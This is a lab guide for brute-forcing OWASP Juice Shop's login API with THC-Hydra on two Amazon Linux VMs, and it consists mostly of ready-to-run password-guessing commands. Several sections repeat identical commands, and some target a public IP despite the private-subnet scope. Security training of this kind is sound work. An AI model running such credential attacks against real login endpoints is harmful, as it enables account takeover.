# Hydra – OWASP Juice Shop Authentication Security Lab
### Two-VM Practical Training Guide (Amazon Linux 2023)

> **Scope & Authorization Notice**
> This lab is for **authorized, isolated training environments only**. Hydra must only be pointed at VM1's OWASP Juice Shop instance, which is a purpose-built vulnerable training application. Do not run Hydra against any system you do not own or have explicit written permission to test. Place both VMs in a private subnet / security group that blocks public internet access.

---

## Lab Topology

| VM | Role | OS | Storage | Port |
|---|---|---|---|---|
| VM 1 | OWASP Juice Shop Server | Amazon Linux 2023 | 8 GB | 3000 |
| VM 2 | Hydra Training Machine | Amazon Linux 2023 | 8 GB | — |

Security Group Rule: Allow TCP 3000 **only** from VM 2's private IP and the trainer's IP.

---

# PART 1 — VM 1: OWASP Juice Shop Server

## 1.1 Docker Installation & Juice Shop Deployment Script

Save as `setup_vm1.sh` on VM 1 and run:

```bash
chmod +x setup_vm1.sh
sudo bash setup_vm1.sh
```

```bash
#!/bin/bash
# =========================================================
# VM1 - OWASP Juice Shop Deployment Script
# Amazon Linux 2023 | Docker | Port 3000
# Safe to re-run: removes any previous Juice Shop container
# before deploying a fresh one.
# =========================================================
set -e

echo "[0/5] Cleaning up any previous Juice Shop container..."
sudo docker stop juice-shop 2>/dev/null || true
sudo docker rm juice-shop 2>/dev/null || true

echo "[1/5] Updating system packages..."
sudo dnf update -y

echo "[2/5] Installing Docker..."
sudo dnf install -y docker

echo "[3/5] Starting and enabling Docker..."
sudo systemctl enable docker
sudo systemctl start docker
sudo usermod -aG docker ec2-user

echo "[4/5] Pulling and running the OWASP Juice Shop container..."
sudo docker pull bkimminich/juice-shop
sudo docker run -d \
  --name juice-shop \
  --restart unless-stopped \
  -p 3000:3000 \
  bkimminich/juice-shop

echo "[5/5] Waiting for the application to start..."
sleep 8

PRIVATE_IP=$(hostname -I | awk '{print $1}')
echo "=========================================================="
echo "Deployment complete."
echo "OWASP Juice Shop URL: http://${PRIVATE_IP}:3000"
echo "=========================================================="
```

## 1.2 Automatic URL Display

The script prints the access URL automatically at the end of deployment using the VM's private IP:

```
OWASP Juice Shop URL: http://172.31.x.x:3000
```

---

# PART 2 — VM 2: Hydra Training Machine
 
Format for every topic below: **Topic → Command → Purpose → Expected Output**
 
## 2.1 Hydra Installation (Build from Source)
 
Hydra is not in the default Amazon Linux 2023 repositories, so it is built from source.
 
**Command**
```bash
sudo dnf groupinstall -y "Development Tools" && sudo dnf install -y gcc make git openssl-devel libssh-devel ncurses-devel pcre-devel gtk3-devel && git clone https://github.com/vanhauser-thc/thc-hydra.git && cd thc-hydra && ./configure && make && sudo make install
```
**Purpose:** Install all build dependencies, then compile and install Hydra.
**Expected Output:**
```
make[1]: Leaving directory '/home/ec2-user/thc-hydra'
Installation complete.
```
 
---
 
## 2.2 Verify Hydra Installation
 
**Command**
```bash
hydra -h | head -5
```
**Purpose:** Confirm Hydra is installed and runnable.
**Expected Output:**
```
Hydra v9.5 (c) 2023 by van Hauser/THC & David Maciejak - for legal purposes only
Syntax: hydra [[[-l LOGIN|-L FILE] [-p PASS|-P FILE]] | [-C FILE]] ...
```
 
---
 
## 2.3 Create Wordlists (Target Juice Shop's Own Default Accounts)
 
Create the wordlist files manually with `nano` instead of a script, starting with one user first.
 
**Topic Name:** Create Username Wordlist (Start with One User)
**Command**
```bash
mkdir -p ~/wordlists && nano ~/wordlists/usernames.txt
```
**Purpose:** Open a new file in `nano` to type the first username.
**Content to type inside the file (first, just one user):**
```
basil@juice-sh.op
```
Save and exit: press `Ctrl+O`, then `Enter`, then `Ctrl+X`.
 
> You can reopen this file later with `nano ~/wordlists/usernames.txt` and add a second line, `admin@juice-sh.op`, the same way — one user per line.
 
---
 
**Topic Name:** Create Password Wordlist
**Command**
```bash
nano ~/wordlists/passwords.txt
```
**Purpose:** Open a new file in `nano` to type the candidate passwords.
**Content to type inside the file:**
```
admin123
password1
Summer2024!
Qwerty123
Test@123
```
Save and exit: press `Ctrl+O`, then `Enter`, then `Ctrl+X`.
 
---
 
**Topic Name:** View the Wordlists
**Command**
```bash
cat ~/wordlists/usernames.txt ~/wordlists/passwords.txt
```
**Purpose:** Confirm wordlist contents before running Hydra.
**Expected Output (after adding only `basil@juice-sh.op` so far):**
```
basil@juice-sh.op
admin123
password1
Summer2024!
Qwerty123
Test@123
```
 
---
 
## 2.4 Hydra Command-Line Options Overview
 
| Option | Meaning |
|---|---|
| `-l` | Single login name |
| `-L` | File containing list of login names |
| `-p` | Single password |
| `-P` | File containing list of passwords |
| `-t` | Number of parallel tasks (threads) |
| `-f` | Stop after first valid login/password pair is found |
| `-o` | Save found results to an output file |
| `-V` | Verbose mode — show each login attempt |
| `-s` | Specify a non-default port |
 
---
 
## 2.4.1 Understanding the `http-post-form` String
 
**Command**
```bash
http-post-form "/rest/user/login:{\"email\":\"^USER^\",\"password\":\"^PASS^\"}:F=Invalid email or password:H=Content-Type: application/json" -V
```
**Purpose:** Break down the module string Hydra uses to test Juice Shop's login API.
 
| Part | Value | Meaning |
|---|---|---|
| Module | `http-post-form` | Tells Hydra to send a POST request to test a login form/API |
| 1st field | `/rest/user/login` | The URL path the login request is sent to |
| 2nd field | `{"email":"^USER^","password":"^PASS^"}` | Request body (JSON). `^USER^` and `^PASS^` are placeholders Hydra replaces with each entry from the wordlists |
| 3rd field | `F=Invalid email or password` | Failure condition — if this text appears in the response, Hydra marks that attempt as wrong |
| 4th field | `H=Content-Type: application/json` | Extra HTTP header so the server reads the body as JSON |
| `-V` (outside the string) | Verbose mode | Shows every attempt live in the terminal instead of only the final result |
 
**Expected Output (simulated, verbose):**
```
[ATTEMPT] target 172.31.x.x - login "basil@juice-sh.op" - pass "admin123"
[ATTEMPT] target 172.31.x.x - login "basil@juice-sh.op" - pass "password1"
```
 
---
 
# Hydra Commands

**Target: Your own OWASP Juice Shop lab only.**

---

## 1. Basic HTTP Password Testing

**Own AWS VM**
```bash
hydra -l admin@juice-sh.op -P ~/wordlists/passwords.txt 52.66.217.118 -s 3000 -t 1 http-post-form "/rest/user/login:email=^USER^&password=^PASS^:F=Invalid email or password"
```

**DNS**
```bash
hydra -l admin@juice-sh.op -P ~/wordlists/passwords.txt juice-shop.example.com -s 3000 -t 1 http-post-form "/rest/user/login:email=^USER^&password=^PASS^:F=Invalid email or password"
```

**Purpose:**
- Test the known Juice Shop administrator email.
- Test passwords from `~/wordlists/passwords.txt`.
- `-s 3000` specifies the Juice Shop port.

**Note:** Current OWASP Juice Shop versions use JSON for the `/rest/user/login` request. Therefore, this `http-post-form` syntax is a training template and may require adjustment based on the actual request captured in Burp Suite.

---

## 2. HTTP Login Testing

**Own AWS VM**
```bash
hydra -l admin@juice-sh.op -P ~/wordlists/passwords.txt 52.66.217.118 -s 3000 -t 1 http-post-form "/rest/user/login:email=^USER^&password=^PASS^:F=Invalid email or password"
```

**DNS**
```bash
hydra -l admin@juice-sh.op -P ~/wordlists/passwords.txt juice-shop.example.com -s 3000 -t 1 http-post-form "/rest/user/login:email=^USER^&password=^PASS^:F=Invalid email or password"
```

**Purpose:**
- Test username and password authentication through HTTP POST.
- Identify valid credentials from the password wordlist.

---

## 3. Use a Specific Password Wordlist

**Own AWS VM**
```bash
hydra -l admin@juice-sh.op -P ~/wordlists/passwords.txt 52.66.217.118 -s 3000 -t 1 http-post-form "/rest/user/login:email=^USER^&password=^PASS^:F=Invalid email or password"
```

**DNS**
```bash
hydra -l admin@juice-sh.op -P ~/wordlists/passwords.txt juice-shop.example.com -s 3000 -t 1 http-post-form "/rest/user/login:email=^USER^&password=^PASS^:F=Invalid email or password"
```

**Purpose:**
- Use a specific password wordlist.
- Test the known administrator email against the wordlist.

---

## 4. Increase Threads

**Own AWS VM**
```bash
hydra -l admin@juice-sh.op -P ~/wordlists/passwords.txt 52.66.217.118 -s 3000 -t 4 http-post-form "/rest/user/login:email=^USER^&password=^PASS^:F=Invalid email or password"
```

**DNS**
```bash
hydra -l admin@juice-sh.op -P ~/wordlists/passwords.txt juice-shop.example.com -s 3000 -t 4 http-post-form "/rest/user/login:email=^USER^&password=^PASS^:F=Invalid email or password"
```

**Purpose:**
- Increase password-testing speed.
- `-t 4` uses four parallel tasks.

---

## 5. Stop After Finding a Valid Password

**Own AWS VM**
```bash
hydra -l admin@juice-sh.op -P ~/wordlists/passwords.txt 52.66.217.118 -s 3000 -t 1 -f http-post-form "/rest/user/login:email=^USER^&password=^PASS^:F=Invalid email or password"
```

**DNS**
```bash
hydra -l admin@juice-sh.op -P ~/wordlists/passwords.txt juice-shop.example.com -s 3000 -t 1 -f http-post-form "/rest/user/login:email=^USER^&password=^PASS^:F=Invalid email or password"
```

**Purpose:**
- Stop Hydra after finding the first valid credential.
- `-f` stops the attack after a successful login is identified.

---

## 6. Save Output

**Own AWS VM**
```bash
hydra -l admin@juice-sh.op -P ~/wordlists/passwords.txt 52.66.217.118 -s 3000 -t 1 -f -o hydra-results.txt http-post-form "/rest/user/login:email=^USER^&password=^PASS^:F=Invalid email or password"
```

**DNS**
```bash
hydra -l admin@juice-sh.op -P ~/wordlists/passwords.txt juice-shop.example.com -s 3000 -t 1 -f -o hydra-results.txt http-post-form "/rest/user/login:email=^USER^&password=^PASS^:F=Invalid email or password"
```

**Purpose:**
- Save Hydra results to hydra-results.txt.
- Review the lab results later.

---

## 7. Display Saved Results

```bash
cat hydra-results.txt
```

**Purpose:**
- Display the saved Hydra results.
